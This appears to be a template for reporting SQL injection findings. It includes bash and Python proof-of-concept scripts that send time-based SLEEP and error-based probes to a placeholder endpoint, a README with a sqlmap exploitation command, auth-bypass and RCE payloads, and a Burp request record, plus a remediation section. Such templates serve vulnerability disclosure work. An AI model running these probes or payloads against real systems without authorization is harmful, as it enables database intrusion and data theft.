---
type: sqli
---

# SQLi PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"

echo "=== Step 1: Baseline timing ==="
for i in 1 2 3; do
  (time curl -sS "${TARGET}{ENDPOINT}" -o /dev/null) 2>&1 | grep real
done

echo "=== Step 2: Timing probe (SLEEP 5) ==="
for i in 1 2 3; do
  (time curl -sS "${TARGET}{ENDPOINT}?q=test'+AND+SLEEP(5)--+-" -o /dev/null) 2>&1 | grep real
done

echo "=== Step 3: Error probe ==="
curl -sS "${TARGET}{ENDPOINT}?q=test'" | head -c 1000
echo ""

echo "Oracle: timing_delta >= 4s across 3 runs AND DB error signature in error probe"
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}
"""
import re
import statistics
import sys
import time

import requests

TARGET = "https://{TARGET_HOST}"
ENDPOINT = "{ENDPOINT}"
TIMING_PAYLOAD = "{PAYLOAD}"  # e.g. "' AND SLEEP(5)--"
ERROR_PAYLOAD = "'"

DB_ERROR_PATTERNS = [
    r"You have an error in your SQL syntax",
    r"MySQL server version",
    r"PG::SyntaxError",
    r"PostgreSQL.*ERROR",
    r"Microsoft OLE DB Provider",
    r"Unclosed quotation mark",
    r"ORA-\d{5}",
    r"SQLite.*(SQLException|Error)",
]


def time_request(params: dict, runs: int = 3) -> list[float]:
    samples = []
    for _ in range(runs):
        t0 = time.time()
        requests.get(f"{TARGET}{ENDPOINT}", params=params, timeout=15)
        samples.append(time.time() - t0)
    return samples


def main() -> int:
    baseline = time_request({"q": "test"})
    probe = time_request({"q": f"test{TIMING_PAYLOAD}"})

    b_med = statistics.median(baseline)
    p_med = statistics.median(probe)
    delta = p_med - b_med
    print(f"baseline median: {b_med:.2f}s")
    print(f"probe median:    {p_med:.2f}s")
    print(f"delta:           {delta:.2f}s")

    timing_confirmed = 4.0 <= delta <= 7.0

    r_err = requests.get(f"{TARGET}{ENDPOINT}", params={"q": f"test{ERROR_PAYLOAD}"}, timeout=10)
    db_err = any(re.search(p, r_err.text, re.IGNORECASE) for p in DB_ERROR_PATTERNS)
    print(f"error signature: {'yes' if db_err else 'no'}")

    if timing_confirmed or db_err:
        print("\n[VULNERABLE] SQLi confirmed")
        return 0
    else:
        print("\n[NOT_VULNERABLE]")
        return 1


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: SQL Injection
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The `q` parameter at `{ENDPOINT}` concatenates user input into a SQL query without
parameterization. An attacker can inject `' AND SLEEP(N)--` to trigger time-based
blind SQLi, or coerce a DB-specific error disclosing the backend DBMS.

## Reproduction

### Prerequisites
- `python3 + requests` or `curl`
- `sqlmap` optional (for automated exploitation after confirmation)

### Steps
1. Run `python3 poc.py`
2. Verify timing delta ≥ 4s between baseline and probe across 3 runs (rules out jitter)
3. Verify DB error signature in the error probe (if error-based path applies)

### Automated exploitation
```bash
sqlmap -u "https://{TARGET_HOST}{ENDPOINT}?q=test" \
  --technique=BT --level=5 --risk=3 --batch
```

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Data exfiltration**: dump full DB contents via `UNION SELECT` or blind boolean extraction
- **Authentication bypass**: `' OR 1=1--` in login forms
- **RCE (if stacked queries allowed)**: `; COPY ... FROM PROGRAM` (PostgreSQL), `INTO OUTFILE` (MySQL)
- **Regulatory**: PII exposure → GDPR / PCI-DSS violation

## Suggested Fix

1. **Prepared statements / parameterized queries** — the only robust defense
2. ORM with safe query builders; avoid raw SQL with concatenation
3. Principle of least privilege for DB user (no `FILE`, `SUPER`, `CREATE ROUTINE`)
4. WAF as defense-in-depth (not primary control)
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}?q=test%27+AND+SLEEP(5)--+-</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>GET</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[GET {ENDPOINT}?q=test%27+AND+SLEEP(5)--+- HTTP/1.1
Host: {TARGET_HOST}

]]></request>
    <comment>SQLi — timing probe; expect ≥4s latency diff vs baseline</comment>
  </item>
</items>
```
